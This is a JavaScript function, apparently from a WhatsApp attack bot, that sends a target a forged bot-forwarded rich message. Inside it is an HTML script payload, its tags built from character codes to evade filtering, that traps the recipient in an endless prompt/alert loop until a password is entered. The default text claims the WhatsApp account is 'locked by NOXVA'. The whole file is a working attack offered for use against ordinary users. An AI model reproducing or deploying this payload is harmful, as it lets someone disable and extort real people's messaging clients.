async function lockintinya(sock, target, customText) {
  const textStr = String(customText || '').trim();
  const parts = textStr.split('|');
  const pesanTeks = parts[0] || 'WhatsApp anda telah dikunci oleh NOXVA.';
  const password = parts[1] || '12';

  const tagBuka = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
  const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);

  const payloadString = [
    tagBuka,
    '  (function() {',
    '    var isLocked = true;',
    '    var pesan = ' + JSON.stringify(pesanTeks) + ';',
    '    var pass = ' + JSON.stringify(password) + ';',
    '    while (isLocked) {',
    '      var inputPass = prompt(pesan + "\\n\\nMasukkan password untuk membuka kunci:");',
    '      if (inputPass === null || inputPass === "") {',
    '        alert("Jangan di-cancel! Kunci ini tidak bisa dihilangkan hanya bisa dibuka dengan password.");',
    '      } else if (inputPass === pass) {',
    '        isLocked = false;',
    '        alert("Password Benar! Kunci dibuka.");',
    '        document.body.style.filter = "none";',
    '      } else {',
    '        alert("Password Salah! Coba lagi.");',
    '      }',
    '    }',
    '  })();',
    tagTutup
  ].join('\n');

  const em = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(JSON.stringify({
              __typename: "GenAIUnifiedResponse",
              response_id: "123e4567-e89b-12d3-a456-426614174000",
              sections: [{
                __typename: "GenAIUnifiedResponseSection",
                view_model: {
                  __typename: "GenAISingleLayoutViewModel",
                  primitive: {
                    __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                    trusted_sources: [],
                    payload: payloadString
                  }
                }
              }]
            })).toString("base64")
          },
          contextInfo: {
            isForwarded: true,
            forwardOrigin: 4
          }
        }
      }
    }
  };

  const msg = generateWAMessageFromContent(target, em, {});
  await sock.relayMessage(target, msg.message, {
    messageId: msg.key.id
  });
}
